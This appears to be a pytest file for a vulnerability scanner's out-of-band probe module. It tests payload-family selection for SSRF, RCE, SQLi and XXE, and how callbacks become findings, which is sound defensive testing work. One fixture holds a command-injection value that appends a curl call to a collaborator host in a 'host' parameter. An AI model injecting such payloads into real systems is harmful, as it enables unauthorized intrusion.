from __future__ import annotations

from sage.core.oob_payloads import (
    build_oob_findings,
    family_payload,
    oob_probe_params_at,
)


def test_oob_probe_params_selects_families_by_param_name():
    p = oob_probe_params_at("http://t/api", "next", "query", "http://x")
    assert p["param"] == "next"
    assert p["families"][0] == "ssrf"  # url-ish param prioritises SSRF
    assert "rce" in p["families"]


def test_oob_probe_params_adds_sqli_for_id_param():
    p = oob_probe_params_at("http://t/item", "id", "query", "5")
    assert "sqli" in p["families"]
    assert p["baseline_value"] == "5"


def test_oob_probe_params_infers_ssrf_from_opaque_url_value():
    params = oob_probe_params_at(
        "http://t/process?v=http://example.com/",
        "v",
        "query",
        "http://example.com/",
    )

    assert params["families"][0] == "ssrf"


def test_family_payload_embeds_callback():
    cb = "http://127.0.0.1:9/oob/ssrf/tok"
    assert family_payload("ssrf", "1", cb) == cb
    assert cb in family_payload("rce", "1", cb)
    assert family_payload("xxe", "1", cb).startswith("<?xml")
    assert family_payload("unknown", "1", cb) is None


def test_build_oob_findings_only_for_received_tokens():
    probes = [
        {"type": "oob_probe", "token": "a", "family": "ssrf", "param": "url"},
        {"type": "oob_probe", "token": "b", "family": "rce", "param": "url"},
    ]
    findings = build_oob_findings(probes, {"a"})
    classes = {f["vuln_class"] for f in findings}
    assert classes == {"SSRF"}  # only the token that called back
    assert findings[0]["status"] == "confirmed"


def test_build_oob_findings_dedupes_per_class_keeping_highest_confidence():
    probes = [
        {"type": "oob_probe", "token": "a", "family": "ssrf", "param": "p1"},
        {"type": "oob_probe", "token": "b", "family": "ssrf", "param": "p2"},
    ]
    findings = build_oob_findings(probes, {"a", "b"})
    assert len(findings) == 1 and findings[0]["vuln_class"] == "SSRF"


def test_build_oob_findings_carries_request_to_callback_attribution():
    probe = {
        "type": "oob_probe", "token": "abc123", "family": "rce", "param": "host",
        "request_method": "POST", "request_url": "http://target/ping", "location": "data",
        "injected_value": "127.0.0.1;curl http://collab/oob/rce/abc123;",
        "response_status": 200,
    }
    control = {**probe, "token": "control", "control": True}
    repeat = {**probe, "token": "def456", "control": False}
    finding = build_oob_findings([control, probe, repeat], {"abc123", "def456"})[0]
    assert "POST http://target/ping" in finding["rationale"]
    assert "callback token abc123" in finding["rationale"]
    assert "HTTP status 200" in finding["rationale"]
    assert "Control token control received no callback" in finding["rationale"]
    assert build_oob_findings([control, probe, repeat], {"abc123"}) == []
    assert build_oob_findings([control, probe, repeat], {"control", "abc123", "def456"}) == []
